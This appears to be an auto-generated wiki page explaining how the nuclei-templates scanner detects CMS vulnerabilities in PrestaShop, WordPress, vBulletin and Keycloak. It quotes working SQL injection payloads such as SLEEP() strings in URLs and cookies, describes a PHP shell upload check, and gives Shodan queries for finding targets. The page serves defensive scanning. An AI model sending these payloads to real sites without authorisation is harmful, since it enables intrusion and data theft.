Some misconfiguration templates detect exposed cloud resources:

### Azure Blob Detection

The `azure-blob-core-detect.yaml` template identifies references to Azure Blob Storage via [http/miscellaneous/azure-blob-core-detect.yaml:17-24]():

```yaml
matchers:
  - type: word
    part: response
    words:
      - "blob.core.windows.net"
```

This simple detection identifies potential data exposure through cloud storage URLs.

Sources: [http/miscellaneous/azure-blob-core-detect.yaml:1-25]()

## Summary

The exposed panels and misconfigurations detection system provides:

1.  **1,342 Panel Templates**: Comprehensive coverage of administrative interfaces across technologies
2.  **Misconfiguration Detection**: HTTPS redirects, public signups, data exposure, insecure headers, and cookie settings.
3.  **Structured Methodology**: Consistent matcher patterns and severity classification
4.  **External Integration**: Shodan/FOFA queries for reconnaissance
5.  **Foundation for Workflows**: Panel detection triggers credential testing and exploitation chains

These templates serve as the reconnaissance phase in security testing, identifying attack surfaces before exploitation attempts.

---

# Page: CMS-Specific Vulnerabilities

# CMS-Specific Vulnerabilities

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [http/cves/2014/CVE-2014-4942.yaml](http/cves/2014/CVE-2014-4942.yaml)
- [http/cves/2015/CVE-2015-4455.yaml](http/cves/2015/CVE-2015-4455.yaml)
- [http/cves/2016/CVE-2016-6195.yaml](http/cves/2016/CVE-2016-6195.yaml)
- [http/cves/2018/CVE-2018-8823.yaml](http/cves/2018/CVE-2018-8823.yaml)
- [http/cves/2019/CVE-2019-0232.yaml](http/cves/2019/CVE-2019-0232.yaml)
- [http/cves/2019/CVE-2019-7139.yaml](http/cves/2019/CVE-2019-7139.yaml)
- [http/cves/2020/CVE-2020-9483.yaml](http/cves/2020/CVE-2020-9483.yaml)
- [http/cves/2022/CVE-2022-0140.yaml](http/cves/2022/CVE-2022-0140.yaml)
- [http/cves/2022/CVE-2022-22897.yaml](http/cves/2022/CVE-2022-22897.yaml)
- [http/cves/2022/CVE-2022-29775.yaml](http/cves/2022/CVE-2022-29775.yaml)
- [http/cves/2022/CVE-2022-31101.yaml](http/cves/2022/CVE-2022-31101.yaml)
- [http/cves/2022/CVE-2022-41473.yaml](http/cves/2022/CVE-2022-41473.yaml)
- [http/cves/2022/CVE-2022-42118.yaml](http/cves/2022/CVE-2022-42118.yaml)
- [http/cves/2022/CVE-2022-44727.yaml](http/cves/2022/CVE-2022-44727.yaml)
- [http/cves/2023/CVE-2023-0334.yaml](http/cves/2023/CVE-2023-0334.yaml)
- [http/cves/2023/CVE-2023-0448.yaml](http/cves/2023/CVE-2023-0448.yaml)
- [http/cves/2023/CVE-2023-1780.yaml](http/cves/2023/CVE-2023-1780.yaml)
- [http/cves/2023/CVE-2023-23491.yaml](http/cves/2023/CVE-2023-23491.yaml)
- [http/cves/2023/CVE-2023-2479.yaml](http/cves/2023/CVE-2023-2479.yaml)
- [http/cves/2023/CVE-2023-27032.yaml](http/cves/2023/CVE-2023-27032.yaml)
- [http/cves/2023/CVE-2023-27034.yaml](http/cves/2023/CVE-2023-27034.yaml)
- [http/cves/2023/CVE-2023-2745.yaml](http/cves/2023/CVE-2023-2745.yaml)
- [http/cves/2023/CVE-2023-28665.yaml](http/cves/2023/CVE-2023-28665.yaml)
- [http/cves/2023/CVE-2023-30150.yaml](http/cves/2023/CVE-2023-30150.yaml)
- [http/cves/2023/CVE-2023-30943.yaml](http/cves/2023/CVE-2023-30943.yaml)
- [http/cves/2023/CVE-2023-3139.yaml](http/cves/2023/CVE-2023-3139.yaml)
- [http/cves/2023/CVE-2023-34993.yaml](http/cves/2023/CVE-2023-34993.yaml)
- [http/cves/2023/CVE-2023-36144.yaml](http/cves/2023/CVE-2023-36144.yaml)
- [http/cves/2023/CVE-2023-36845.yaml](http/cves/2023/CVE-2023-36845.yaml)
- [http/cves/2023/CVE-2023-37645.yaml](http/cves/2023/CVE-2023-37645.yaml)
- [http/cves/2023/CVE-2023-39143.yaml](http/cves/2023/CVE-2023-39143.yaml)
- [http/cves/2023/CVE-2023-39600.yaml](http/cves/2023/CVE-2023-39600.yaml)
- [http/cves/2023/CVE-2023-39677.yaml](http/cves/2023/CVE-2023-39677.yaml)
- [http/cves/2023/CVE-2023-41892.yaml](http/cves/2023/CVE-2023-41892.yaml)
- [http/cves/2023/CVE-2023-45375.yaml](http/cves/2023/CVE-2023-45375.yaml)
- [http/cves/2023/CVE-2023-46347.yaml](http/cves/2023/CVE-2023-46347.yaml)
- [http/cves/2023/CVE-2023-47253.yaml](http/cves/2023/CVE-2023-47253.yaml)
- [http/cves/2023/CVE-2023-5003.yaml](http/cves/2023/CVE-2023-5003.yaml)
- [http/cves/2023/CVE-2023-5074.yaml](http/cves/2023/CVE-2023-5074.yaml)
- [http/cves/2023/CVE-2023-50917.yaml](http/cves/2023/CVE-2023-50917.yaml)
- [http/cves/2023/CVE-2023-5360.yaml](http/cves/2023/CVE-2023-5360.yaml)
- [http/cves/2023/CVE-2023-5556.yaml](http/cves/2023/CVE-2023-5556.yaml)
- [http/cves/2023/CVE-2023-5561.yaml](http/cves/2023/CVE-2023-5561.yaml)
- [http/cves/2023/CVE-2023-6063.yaml](http/cves/2023/CVE-2023-6063.yaml)
- [http/cves/2024/CVE-2024-0939.yaml](http/cves/2024/CVE-2024-0939.yaml)
- [http/cves/2024/CVE-2024-1071.yaml](http/cves/2024/CVE-2024-1071.yaml)
- [http/cves/2024/CVE-2024-11921.yaml](http/cves/2024/CVE-2024-11921.yaml)
- [http/cves/2024/CVE-2024-1210.yaml](http/cves/2024/CVE-2024-1210.yaml)
- [http/cves/2024/CVE-2024-12209.yaml](http/cves/2024/CVE-2024-12209.yaml)
- [http/cves/2024/CVE-2024-20419.yaml](http/cves/2024/CVE-2024-20419.yaml)
- [http/cves/2024/CVE-2024-22207.yaml](http/cves/2024/CVE-2024-22207.yaml)
- [http/cves/2024/CVE-2024-23917.yaml](http/cves/2024/CVE-2024-23917.yaml)
- [http/cves/2024/CVE-2024-2879.yaml](http/cves/2024/CVE-2024-2879.yaml)
- [http/cves/2024/CVE-2024-31982.yaml](http/cves/2024/CVE-2024-31982.yaml)
- [http/cves/2024/CVE-2024-32737.yaml](http/cves/2024/CVE-2024-32737.yaml)
- [http/cves/2024/CVE-2024-36117.yaml](http/cves/2024/CVE-2024-36117.yaml)
- [http/cves/2024/CVE-2024-50340.yaml](http/cves/2024/CVE-2024-50340.yaml)
- [http/cves/2024/CVE-2024-5276.yaml](http/cves/2024/CVE-2024-5276.yaml)
- [http/cves/2024/CVE-2024-6028.yaml](http/cves/2024/CVE-2024-6028.yaml)
- [http/cves/2025/CVE-2025-11307.yaml](http/cves/2025/CVE-2025-11307.yaml)
- [http/cves/2025/CVE-2025-51586.yaml](http/cves/2025/CVE-2025-51586.yaml)
- [http/exposed-panels/cgit-panel.yaml](http/exposed-panels/cgit-panel.yaml)
- [http/exposed-panels/mealie-panel.yaml](http/exposed-panels/mealie-panel.yaml)
- [http/exposed-panels/prestashop-admin-panel.yaml](http/exposed-panels/prestashop-admin-panel.yaml)
- [http/exposed-panels/qualitor-itsm-panel.yaml](http/exposed-panels/qualitor-itsm-panel.yaml)
- [http/exposures/configs/joomla-config-dist-file.yaml](http/exposures/configs/joomla-config-dist-file.yaml)
- [http/misconfiguration/apache/apache-tomcat-manager-path-normalization.yaml](http/misconfiguration/apache/apache-tomcat-manager-path-normalization.yaml)
- [http/misconfiguration/django-debug-config-enabled.yaml](http/misconfiguration/django-debug-config-enabled.yaml)
- [http/misconfiguration/pgwatch2-db-exposure.yaml](http/misconfiguration/pgwatch2-db-exposure.yaml)
- [http/technologies/sap/sap-netweaver-webgui.yaml](http/technologies/sap/sap-netweaver-webgui.yaml)
- [http/technologies/wordpress/plugins/wp-file-manager.yaml](http/technologies/wordpress/plugins/wp-file-manager.yaml)
- [http/technologies/wordpress/plugins/wp-reset.yaml](http/technologies/wordpress/plugins/wp-reset.yaml)
- [http/vulnerabilities/prestashop/prestashop-apmarketplace-sqli.yaml](http/vulnerabilities/prestashop/prestashop-apmarketplace-sqli.yaml)
- [http/vulnerabilities/prestashop/prestashop-blocktestimonial-file-upload.yaml](http/vulnerabilities/prestashop/prestashop-blocktestimonial-file-upload.yaml)
- [http/vulnerabilities/prestashop/prestashop-cartabandonmentpro-file-upload.yaml](http/vulnerabilities/prestashop/prestashop-cartabandonmentpro-file-upload.yaml)
- [http/vulnerabilities/vbulletin/arcade-php-sqli.yaml](http/vulnerabilities/vbulletin/arcade-php-sqli.yaml)
- [http/vulnerabilities/vbulletin/vbulletin-ajaxreg-sqli.yaml](http/vulnerabilities/vbulletin/vbulletin-ajaxreg-sqli.yaml)
- [http/vulnerabilities/vbulletin/vbulletin-search-sqli.yaml](http/vulnerabilities/vbulletin/vbulletin-search-sqli.yaml)
- [http/vulnerabilities/wordpress/wordpress-accessible-wpconfig.yaml](http/vulnerabilities/wordpress/wordpress-accessible-wpconfig.yaml)
- [http/vulnerabilities/wordpress/wordpress-debug-log.yaml](http/vulnerabilities/wordpress/wordpress-debug-log.yaml)
- [http/vulnerabilities/wordpress/wordpress-xmlrpc-detect.yaml](http/vulnerabilities/wordpress/wordpress-xmlrpc-detect.yaml)
- [http/vulnerabilities/wordpress/wp-footnote-xss.yaml](http/vulnerabilities/wordpress/wp-footnote-xss.yaml)
- [network/detection/smtp-detect.yaml](network/detection/smtp-detect.yaml)
- [ssl/c2/onimai-rat-c2.yaml](ssl/c2/onimai-rat-c2.yaml)

</details>



## Purpose and Scope

This document details how the nuclei-templates repository handles and catalogs vulnerabilities specific to Content Management Systems (CMS). It covers:

- **WordPress**: Plugin-specific vulnerabilities with version tracking for 84+ plugins
- **PrestaShop**: Module vulnerabilities, primarily SQL injection in third-party addons
- **vBulletin**: Forum software vulnerabilities
- **Other CMS platforms**: Joomla, Drupal, and related systems

The repository includes templates for both core CMS vulnerabilities and plugin/module-specific exploits. For general web application vulnerabilities not specific to CMS platforms, see page 3.2. For CMS-specific workflows that chain detection and exploitation, see page 5.2.

## Template Organization and Structure

CMS vulnerability templates are organized across multiple directories:

| Directory                          | Purpose                      | Example Files                            |
|----------------------------------|------------------------------|----------------------------------------|
| `http/cves/{year}/`              | CVE-specific exploits         | `CVE-2023-39650.yaml` (PrestaShop)     |
| `http/technologies/wordpress/plugins/`  | WordPress plugin detection    | `woocommerce-payments.yaml`             |
| `http/exposed-panels/`           | CMS admin panel detection     | `prestashop-admin-panel.yaml`            |
| `helpers/wordpress/plugins/`     | Plugin version tracking       | `elementor.txt`, `woocommerce.txt`      |
| `workflows/`                    | CMS-specific workflows        | WordPress, Drupal, GitLab workflows      |

The helper files in `helpers/wordpress/plugins/` contain current version numbers for 84+ WordPress plugins, updated daily via automated scraping.

Sources:  
- [helpers/wordpress/plugins/]()  
- [http/cves/]()  
- [http/technologies/wordpress/plugins/]()  
- [http/exposed-panels/prestashop-admin-panel.yaml]()

### Template Structure Example

CMS vulnerability templates follow a consistent structure that includes identification, classification, and detection logic. Below is a breakdown of this structure using a PrestaShop vulnerability as an example:

```yaml
id: CVE-2023-39650                        # Unique identifier (usually CVE ID)

info:
  name: PrestaShop Theme Volty CMS Blog - SQL Injection
  author: mastercho                       # Template author
  severity: critical                      # Vulnerability severity
  description: |                          # Detailed description
    In the module 'Theme Volty CMS Blog' (tvcmsblog) up to versions 4.0.1 
    from Theme Volty for PrestaShop, a guest can perform SQL injection.
  impact: |                               # Impact description
    Successful exploitation could allow arbitrary SQL queries, 
    potentially leading to unauthorized access and data leakage.
  reference:                              # External references
    - https://security.friendsofpresta.org/modules/2023/08/24/tvcmsblog.html
    - https://nvd.nist.gov/vuln/detail/CVE-2023-39650
  classification:                         # Standard classification metrics
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cve-id: CVE-2023-39650
    cwe-id: CWE-89                        # Common Weakness Enumeration 
    epss-score: 0.04685                   # Exploit Probability Scoring System
    epss-percentile: 0.91818
  metadata:                               # Technical metadata
    max-request: 4                        # Maximum number of HTTP requests
    verified: true                        # Whether the vulnerability is verified
    framework: prestashop                 # Target framework
    shodan-query: html:"/tvcmsblog"       # Shodan search query
  tags: time-based-sqli,cve,cve2023,prestashop,sqli,tvcmsblog
```

Sources: [http/cves/2023/CVE-2023-39650.yaml:1-26]()

### Detection Logic

The detection logic section of CMS vulnerability templates contains the HTTP requests and matching conditions used to detect vulnerabilities:

```yaml
flow: http(1) && http(2)  # Logical flow of HTTP requests

http:
  - raw:                  # First HTTP request to verify CMS presence
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_any(tolower(response), "prestashop", "tvcmsblog")'
        internal: true

  - raw:                  # Subsequent requests with SQL injection payloads
      - |
        @timeout: 30s
        GET /module/tvcmsblog/single?SubmitCurrency=1&id=14&id_currency=2&page_type=post"+AND+(SELECT+7826+FROM+(SELECT(SLEEP(10)))oqFL)--+yxoW HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
      # Additional test requests...

    matchers:            # Matchers to confirm vulnerability
      - type: dsl
        name: time-based
        dsl:
          - 'duration_1>=10'
          - 'status_code_1 == 200 && contains(body_1, "tvcmsblog")'
        condition: and
      # Additional matchers...
```

Sources: [http/cves/2023/CVE-2023-39650.yaml:28-70]()

## WordPress Vulnerabilities and Plugin Tracking

### WordPress Plugin Version Tracking System

The repository maintains an automated tracking system for 84+ WordPress plugins via daily scraping from wordpress.org. Plugin versions are stored in `helpers/wordpress/plugins/{plugin-name}.txt`:

```
helpers/wordpress/plugins/
├── elementor.txt              # Contains: 3.30.3
├── woocommerce.txt            # Contains: 10.0.4
├── gutenberg.txt              # Contains: 21.2.0
├── mailpoet.txt               # Contains: 5.12.12
└── ... (80+ more files)
```

These version files are consumed by plugin detection templates to identify outdated installations:

```yaml
http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/woocommerce-payments/readme.txt"
    
    payloads:
      last_version: helpers/wordpress/plugins/woocommerce-payments.txt
    
    extractors:
      - type: regex
        name: internal_detected_version
        group: 1
        regex:
          - '(?i)Stable.tag:\s?([\w.]+)'
    
    matchers:
      - type: dsl
        name: "outdated_version"
        dsl:
          - compare_versions(internal_detected_version, concat("< ", last_version))
```

Sources:  
- [helpers/wordpress/plugins/elementor.txt]()  
- [helpers/wordpress/plugins/woocommerce.txt]()  
- [http/technologies/wordpress/plugins/woocommerce-payments.yaml:16-43]()

### WordPress-Specific CVEs

#### WP Fastest Cache SQL Injection (CVE-2023-6063)

This vulnerability in the WordPress WP Fastest Cache plugin (pre-1.2.2) allows unauthenticated SQL injection by improper sanitization of parameters:

- **Detection**: Initial GET on readme.txt to confirm plugin presence
- **Exploit test**: Time-based SQLi via cookie injection with `SLEEP()` function
- **Matchers**: Checks response time delay and body contents indicating WP login page

Example snippet from detection flow:

```yaml
flow: |
  if (http(1)) {
    for (let i = 0; i < 2; i++) {
      http(2);
    }
  }

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wp-fastest-cache/readme.txt"
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "WP Fastest Cache")'
        condition: and
        internal: true

  - raw:
      - |
        GET /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Cookie: wordpress_logged_in=" AND (SELECT 5025 FROM (SELECT(SLEEP(7)))NkcI) AND "tqKU"="tqKU
    matchers:
      - type: dsl
        dsl:
          - 'duration>=7'
          - 'status_code == 200'
          - 'contains(body, "/wp-")'
        condition: and
```

Sources: [http/cves/2023/CVE-2023-6063.yaml:1-68]()

#### WordPress Plugin LayerSlider SQL Injection (CVE-2024-2879)

The LayerSlider WordPress plugin (7.9.11-7.10.0) is vulnerable to SQL Injection via insufficient escaping of user-supplied parameters in AJAX actions.

Detection involves:

- Confirming plugin presence via static CSS file request
- Sending crafted request with time-based SQLi payload containing `SLEEP(6)`
- Matching delayed response and presence of relevant script tags

Sources: [http/cves/2024/CVE-2024-2879.yaml:1-61]()

#### WP Google Maps Stored XSS (CVE-2025-11307)

Unauthenticated stored cross-site scripting vulnerability in WP Google Maps below version 9.0.48, via unsanitized AJAX actions.

Detection sends:

- POST request with XSS payload embedded in JSON
- Follow-up GET requests verifying execution of payload in JSON responses

Sources: [http/cves/2025/CVE-2025-11307.yaml:1-66]()

### WordPress Plugin Detection Template Structure

Plugin detection templates follow a standardized pattern:

```mermaid
graph TB
    A["WordPress Plugin Detection Template"] --> B["HTTP Request"]
    B --> C["GET /wp-content/plugins/{plugin-name}/readme.txt"]
    C --> D["Version Extraction"]
    D --> E["Regex: (?i)Stable.tag:\\s?([\\w.]+)"]
    E --> F["Version Comparison"]
    F --> G["Load helpers/wordpress/plugins/{plugin-name}.txt"]
    F --> H["compare_versions(detected, latest)"]
    H --> I["outdated_version Matcher"]
    H --> J["detected_version Extractor"]
```

Sources:  
- [http/technologies/wordpress/plugins/woocommerce-payments.yaml]()  
- [http/technologies/wordpress/plugins/complianz-gdpr.yaml]()

## PrestaShop Vulnerabilities

### SQL Injection in PrestaShop Modules

SQL injection is the most common vulnerability type in PrestaShop third-party modules. The repository contains numerous templates for detecting SQL injections in various modules, commonly employing:

- **Time-based SQLi**: Using payloads with `SLEEP()` and measuring response delays.
- **Union-based SQLi**: Forcing injection of UNION SELECT statements with known MD5 hashes.
- **Boolean-based SQLi**: Injecting boolean conditions to detect logical outcome differences.

#### PrestaShop SQL Injection Vulnerabilities

| CVE ID          | Affected Component                  | Detection Method           | Severity  |
|-----------------|-----------------------------------|----------------------------|-----------|
| CVE-2023-39650  | Theme Volty CMS Blog (tvcmsblog)  | Time-based, Boolean-based  | Critical  |
| CVE-2023-46347  | Step by Step products Pack module | Time-based, Union-based    | Critical  |
| CVE-2024-36683  | Products Alert module              | Time-based                 | Critical  |
| CVE-2023-27034  | Jms Blog module                   | Time-based                 | Critical  |
| CVE-2023-30150  | leocustomajax module               | Time-based                 | Critical  |

The detection logic typically involves an initial request to confirm module or CMS presence followed by multiple SQLi payload requests to test for vulnerability. Matched delayed responses or presence of MD5 payload results confirm findings.

Sources:  
- [http/cves/2023/CVE-2023-39650.yaml]()  
- [http/cves/2023/CVE-2023-46347.yaml]()  
- [http/cves/2024/CVE-2024-36683.yaml]()  
- [http/cves/2023/CVE-2023-27034.yaml]()  
- [http/cves/2023/CVE-2023-30150.yaml]()

### Information Disclosure Vulnerability Example

#### PrestaShop User Enumeration (CVE-2025-51586)

A user enumeration vulnerability exists in the AdminLogin controller pre-8.2.3:

- Detects presence of admin panel via many common admin panel paths
- Extracts and validates email addresses leaked via password reset form hidden fields
- Version check ensures payload only runs on vulnerable versions (<8.2.3)

Sources: [http/cves/2025/CVE-2025-51586.yaml]()

### File Upload Vulnerabilities in PrestaShop Modules

Example: Cart Abandonment Pro vulnerable to arbitrary PHP file upload:

- POST multipart form with `.php.png` file extension uploads shell content
- Follow-up request fetches uploaded shell to confirm execution by looking for unique random string inside shell content

Sources: [http/vulnerabilities/prestashop/prestashop-cartabandonmentpro-file-upload.yaml]()

## CMS Vulnerability Detection Architecture

### PrestaShop Vulnerability Detection Architecture

```mermaid
graph TB
    NS["Nuclei Scanner"] --> TPL["PrestaShop CVE Template"]
    TPL --> REQ1["GET / HTTP/1.1"]
    REQ1 --> MAT1["Matcher: contains_any(tolower(response), 'prestashop', 'module_name')"]
    MAT1 --> FLOW["flow: http(1) && http(2)"]
    FLOW --> REQ2["SQL Injection Requests"]
    
    REQ2 --> TIMEBASED["Time-based: @timeout: 30s\\nGET /module/tvcmsblog/single?...SLEEP(10)..."]
    REQ2 --> UNIONBASED["Union-based: GET /module/xipblog/archive?...UNION...CONCAT(md5(...))..."]
    REQ2 --> BOOLBASED["Boolean-based: GET /module/productsalert/...AND 1=1... vs AND 1=2..."]
    
    TIMEBASED --> MATCH_T["duration_1>=10"]
    UNIONBASED --> MATCH_U["contains(body, md5_hash)"]
    BOOLBASED --> MATCH_B["status_code_2 == 200 && status_code_3 == 302"]
    
    MATCH_T --> VULN["Vulnerability Confirmed"]
    MATCH_U --> VULN
    MATCH_B --> VULN
```

Sources:  
- [http/cves/2023/CVE-2023-39650.yaml:28-75]()  
- [http/cves/2023/CVE-2023-27847.yaml:29-70]()  
- [http/cves/2024/CVE-2024-36683.yaml:29-74]()

### PrestaShop Module File Structure

```mermaid
graph TB
    subgraph "PrestaShop Module CVE Template"
        INFO["info:<br/>- framework: prestashop<br/>- shodan-query: html:/module_name<br/>- tags: prestashop,sqli"]
        FLOW["flow: http(1) && http(2)"]
        
        HTTP1["http[0]:<br/>GET /<br/>matchers: contains(prestashop)"]
        
        HTTP2["http[1]:<br/>Multiple SQL payloads<br/>- Time-based: SLEEP()<br/>- Union-based: UNION SELECT<br/>- Boolean-based: AND 1=1 vs AND 1=2"]
        
        MATCHERS["matchers:<br/>- duration_N >= timeout<br/>- contains(body, injected_value)<br/>- status_code differences"]
    end
    
    INFO --> FLOW
    FLOW --> HTTP1
    FLOW --> HTTP2
    HTTP2 --> MATCHERS
```

Sources:  
- [http/cves/2023/CVE-2023-39650.yaml:21-75]()  
- [http/cves/2024/CVE-2024-36683.yaml:21-74]()

## PrestaShop Vulnerability Testing Process

```mermaid
sequenceDiagram
    participant NS as "Nuclei Scanner"
    participant PT as "PrestaShop Template"
    participant CMS as "Target PrestaShop"
    
    NS->>PT: Load template (e.g. CVE-2023-39650)
    NS->>CMS: Send initial request (/)
    CMS->>NS: Response with PrestaShop markers
    NS->>PT: Verify CMS presence
    
    NS->>CMS: Send time-based SQL payload (/module/tvcmsblog/single?...)
    Note over CMS: SQL with SLEEP(10) function executes
    CMS->>NS: Delayed response (>10s)
    
    NS->>CMS: Send boolean test #1 (AND 5484=5484)
    CMS->>NS: Successful response
    NS->>CMS: Send boolean test #2 (AND 5484=5485)
    CMS->>NS: Error or redirect
    
    NS->>PT: Apply matchers
    PT->>NS: Vulnerability confirmed
    NS->>NS: Report vulnerable PrestaShop installation
```

Sources: [http/cves/2023/CVE-2023-39650.yaml:28-75]()

## CMS Admin Panel Detection

The repository includes templates to detect exposed CMS administration panels, enabling targeted vulnerability scanning.

### PrestaShop Admin Panel Detection

PrestaShop installations often use custom admin directory names for security. The detection template tests common variations:

```yaml
id: prestashop-admin-panel

http:
  - method: GET
    path:
      - '{{BaseURL}}/{{paths}}/'
    
    payloads:
      paths:
        - 'backoffice'
        - 'admin-dev'
        - 'backend'
        - 'admin_'
        - 'administrator'
        - 'admin'
        - 'ps-admin'
        # ... 20+ more variations

    matchers:
      - type: word
        part: body
        words:
          - 'PrestaShop'
          - 'class="show-forgot-password'
        condition: and
      
      - type: word
        part: body
        words:
          - 'themes/default/css/admin-theme.css'
          - 'class="show-forgot-password'
        condition: and
```

The template detects both standard PrestaShop panels and modified admin panels by checking for specific CSS files and HTML classes.

Sources: [http/exposed-panels/prestashop-admin-panel.yaml:27-73]()

## vBulletin Forum Vulnerabilities

### vBulletin ForumRunner SQL Injection (CVE-2016-6195)

vBulletin versions 3.6.0 through 4.2.3 contain a SQL injection vulnerability in the forumrunner addon:

```yaml
id: CVE-2016-6195

info:
  name: vBulletin <= 4.2.3 - SQL Injection
  severity: critical
  metadata:
    vendor: vbulletin
    product: vbulletin
    shodan-query: title:"Powered By vBulletin"

http:
  - method: GET
    path:
      - "{{BaseURL}}/forumrunner/request.php?d=1&cmd=get_spam_data&postids=-1%27"
      - "{{BaseURL}}/boards/forumrunner/request.php?d=1&cmd=get_spam_data&postids=-1%27"
      - "{{BaseURL}}/forum/forumrunner/request.php?d=1&cmd=get_spam_data&postids=-1%27"
      # ... multiple installation paths
    
    matchers:
      - type: word
        part: body
        words:
          - "type=dberror"
      - type: status
        status:
          - 200
          - 503
        condition: or
```

The template tests multiple common installation paths for vBulletin forums.

Sources: [http/cves/2016/CVE-2016-6195.yaml:46-69]()

## Keycloak Identity Manager Vulnerabilities

While not a traditional CMS, Keycloak is frequently integrated with CMS platforms for authentication. The repository includes templates for Keycloak vulnerabilities:

### SAML Signature Validation Bypass (CVE-2024-8698)

This vulnerability allows attackers to bypass SAML signature validation:

```yaml
id: CVE-2024-8698

info:
  name: Keycloak - SAML Core Package Signature Validation Flaw
  severity: high
  classification:
    cve-id: CVE-2024-8698
    cwe-id: CWE-347
  metadata:
    vendor: redhat
    product: keycloak
    shodan-query: http.favicon.hash:"-1105083093"

variables:
  AUTH_SESSION_ID_LEGACY: "{{auth_cookie}}"
  RELAYSTATE: "{{relayState}}"

code:
  - engine:
      - py
      - python3
    source: |
      # Python code to manipulate SAML response
      import base64
      from lxml import etree
      # ... SAML manipulation logic
```

The template uses Python code execution to craft malicious SAML responses.

Sources: [http/cves/2024/CVE-2024-8698.yaml:1-104]()

### Broken Access Control (CVE-2024-3656)

Keycloak versions prior to 24.0.5 allow low-privilege users to access admin REST API endpoints:

```yaml
id: CVE-2024-3656

info:
  name: Keycloak < 24.0.5 - Broken Access Control
  severity: high
  tags: cve,cve2024,keycloak,auth-bypass,authenticated

variables:
  username: "{{username}}"
  password: "{{password}}"
  realm: "master"
  code_verifier: "7BhCLfrzYxLzq3XzrfiA8TplZBDciJ0RZepiiDujJKwOaMDzMZWcqGvrCfYH6s735tzxteIUH1vWLP1D2xXm88O9XFEnxcx2"
  code_challenge: "{{ trim_right(replace(replace(base64(hex_decode(sha256(code_verifier))),'/','_'),'+','-'),'=') }}"

http:
  - raw:
      - |
        POST /admin/realms/{{realm}}/testLDAPConnection HTTP/1.1
        Host: {{Hostname}}
        authorization: Bearer {{access_token}}
        content-type: application/json
        
        {
            "action": "testConnection",
            "connectionUrl": "ldap://{{interactsh-url}}/",
            ...
        }
```

This template performs multi-step authentication followed by an attempt to access admin functionality.

Sources: [http/cves/2024/CVE-2024-3656.yaml:36-132]()

## Common CMS Vulnerability Patterns

### SQL Injection Attack Vectors

The repository templates target these common SQL injection points in CMS platforms:

| CMS Platform | Vulnerable Component     | Parameter         | Attack Method             |
|--------------|-------------------------|-------------------|---------------------------|
| PrestaShop   | tvcmsblog module        | `page_type`       | Time-based, Boolean-based |
| PrestaShop   | xipblog module          | `subpage_type`    | Time-based, Union-based   |
| PrestaShop   | productsalert module    | `paemail` (POST)  | Time-based                |
| PrestaShop   | productcomments control | `id_products[]`   | Time-based                |
| PrestaShop   | possearchproducts module | `id_category` (POST) | Time-based            |
| vBulletin    | forumrunner addon       | `postids`         | Error-based               |

Sources:  
- [http/cves/2023/CVE-2023-39650.yaml:45-58]()  
- [http/cves/2023/CVE-2023-27847.yaml:49-54]()  
- [http/cves/2024/CVE-2024-36683.yaml:50-62]()  
- [http/cves/2021/CVE-2021-3110.yaml:36-42]()  
- [http/cves/2023/CVE-2023-30192.yaml:48-52]()  
- [http/cves/2016/CVE-2016-6195.yaml:49-54]()

### Information Disclosure Patterns

CMS information disclosure typically occurs through:

1. **Exposed Debug Files**: WordPress debug.log containing session cookies (CVE-2024-44000)
2. **Readable Configuration Files**: Database credentials in config files
3. **Plugin/Module Metadata**: Version information in readme.txt files

Sources: [http/cves/2024/CVE-2024-44000.yaml:45-64]()

## WordPress Plugin Update Automation

The repository uses automated workflows to keep WordPress plugin version data current.

### Daily Plugin Version Scraper

A GitHub Actions workflow (`wordpress-plugins-update`) runs daily to scrape current versions from wordpress.org:

```mermaid
graph LR
    CRON["Daily Cron Trigger"] --> WF["wordpress-plugins-update Workflow"]
    WF --> SCRAPER["Python Scraper Script"]
    SCRAPER --> WP_ORG["wordpress.org Plugin Directory"]
    WP_ORG --> VERSIONS["Version Extraction"]
    VERSIONS --> UPDATE["Update helpers/wordpress/plugins/*.txt"]
    UPDATE --> COMMIT["Auto-commit to Repository"]
    COMMIT --> NEWADDS["Update .new-additions"]
```

### Plugin Version File Format

Each plugin version file contains a single line with the current stable version:

```
# helpers/wordpress/plugins/elementor.txt
3.30.3

# helpers/wordpress/plugins/woocommerce.txt
10.0.4

# helpers/wordpress/plugins/gutenberg.txt
21.2.0
```

These files are referenced by detection templates via the `payloads` directive:

```yaml
payloads:
  last_version: helpers/wordpress/plugins/elementor.txt

matchers:
  - type: dsl
    dsl:
      - compare_versions(internal_detected_version, concat("< ", last_version))
```

Sources:  
- [helpers/wordpress/plugins/elementor.txt]()  
- [helpers/wordpress/plugins/woocommerce.txt]()  
- [http/technologies/wordpress/plugins/woocommerce-payments.yaml:20-42]()

## Integration with Workflow Systems

CMS vulnerability templates integrate with the workflow system (see page 5) to enable comprehensive security testing:

1. **CMS Detection**: Initial template identifies the CMS platform and version
2. **Tag-based Subtemplate Execution**: Workflows run all templates tagged with the detected CMS
3. **Plugin/Module Enumeration**: Version-specific templates run based on detected plugins
4. **Exploitation**: CVE templates attempt to exploit identified vulnerabilities

For detailed information on CMS-specific workflows, see page 5.2.

## Conclusion

CMS-specific vulnerability templates in the nuclei-templates repository follow a structured approach to detection and verification. They leverage various techniques such as time-based, union-based, and boolean-based SQL injection testing to accurately identify vulnerabilities in CMS platforms. The templates are organized by CVE identifier and year, with detailed metadata to aid in vulnerability management and remediation.

For information about contributing new CMS vulnerability templates, see [Cloud Security Templates](#6.1).

---

# Appendix: Glossary of Common Terms

| Term                | Description                                            |
|---------------------|--------------------------------------------------------|
| SQL Injection (SQLi) | Injection of SQL code into input parameters to manipulate database queries. |
| Time-based SQLi      | SQLi exploiting response delays to confirm injection.  |
| Union-based SQLi     | SQLi using UNION SELECT statements to retrieve data.   |
| Boolean-based SQLi   | SQLi using logic comparisons to infer true/false outcomes. |
| CVE                 | Common Vulnerabilities and Exposures identifier.        |
| CWE                 | Common Weakness Enumeration, a categorization of software weaknesses. |
| Payload             | Malicious input sent to test or exploit vulnerabilities.|
| Matcher             | Condition statements in templates to confirm findings.  |

---

